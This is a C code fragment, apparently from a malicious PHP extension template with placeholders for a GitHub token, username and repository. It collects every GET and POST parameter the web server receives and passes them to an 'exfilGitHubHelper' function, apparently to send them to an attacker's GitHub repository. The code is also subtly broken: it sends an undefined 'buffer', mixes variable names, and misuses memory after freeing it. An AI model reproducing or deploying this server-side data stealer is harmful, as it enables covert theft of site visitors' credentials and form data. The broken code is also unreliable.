char *githubToken = "{{github_token}}";
char *githubUsername = "{{github_username}}";
char *githubRepo = "{{github_repo}}";

zval arr, arr2;
HashTable *myht;
zend_string *key_str;
zend_ulong num_key;
zval *value;

arr = PG(http_globals)[TRACK_VARS_GET];
arr2 = PG(http_globals)[TRACK_VARS_POST];

// GET parameters
int total_len = 1; // 1 for null terminator
if (Z_TYPE(arr) == IS_ARRAY){ 
        myht = Z_ARRVAL(arr);
        ZEND_HASH_FOREACH_KEY_VAL(myht, num_key, key_str, value) { // Macro to iterate through the Hash table
            if (key_str) {
                // Check command
                zval *hash_value = zend_hash_find(myht,key_str);
                char *command = Z_STRVAL_P(hash_value);
                total_len += strlen(ZSTR_VAL(key_str));
                total_len += strlen(command);
                total_len += 2; // for '=' and '&' or null terminator
            }
        } ZEND_HASH_FOREACH_END();
}

char *result = emalloc(total_len * sizeof(char));
result[0] = '\0'; // Initialize the result string

if (Z_TYPE(arr) == IS_ARRAY){ 
        myht = Z_ARRVAL(arr);
        ZEND_HASH_FOREACH_KEY_VAL(myht, num_key, key_str, value) { // Macro to iterate through the Hash table
            if (key_str) {
                zval *hash_value = zend_hash_find(myht,key_str);
                char *command = Z_STRVAL_P(hash_value);
                strcat(result, ZSTR_VAL(key_str));
                strcat(result, "=");
                strcat(result, command);
                strcat(result, "&");
            }
        } ZEND_HASH_FOREACH_END();
}

exfilGitHubHelper(github_username, github_repo, buffer, github_token);
efree(result);

// POST parameters
total_len = 1; // 1 for null terminator
*result = NULL;

if (Z_TYPE(arr2) == IS_ARRAY){ 
        myht = Z_ARRVAL(arr2);
        ZEND_HASH_FOREACH_KEY_VAL(myht, num_key, key_str, value) { // Macro to iterate through the Hash table
            if (key_str) {
                // Check command
                zval *hash_value = zend_hash_find(myht,key_str);
                char *command = Z_STRVAL_P(hash_value);
                total_len += strlen(ZSTR_VAL(key_str));
                total_len += strlen(command);
                total_len += 2; // for '=' and '&' or null terminator
            }
        } ZEND_HASH_FOREACH_END();
}

*result = emalloc(total_len * sizeof(char));
result[0] = '\0'; // Initialize the result string

if (Z_TYPE(arr2) == IS_ARRAY){ 
        myht = Z_ARRVAL(arr2);
        ZEND_HASH_FOREACH_KEY_VAL(myht, num_key, key_str, value) { // Macro to iterate through the Hash table
            if (key_str) {
                zval *hash_value = zend_hash_find(myht,key_str);
                char *command = Z_STRVAL_P(hash_value);
                strcat(result, ZSTR_VAL(key_str));
                strcat(result, "=");
                strcat(result, command);
                strcat(result, "&");
            }
        } ZEND_HASH_FOREACH_END();
}

exfilGitHubHelper(githubUsername, githubRepo, buffer, githubToken);
efree(result);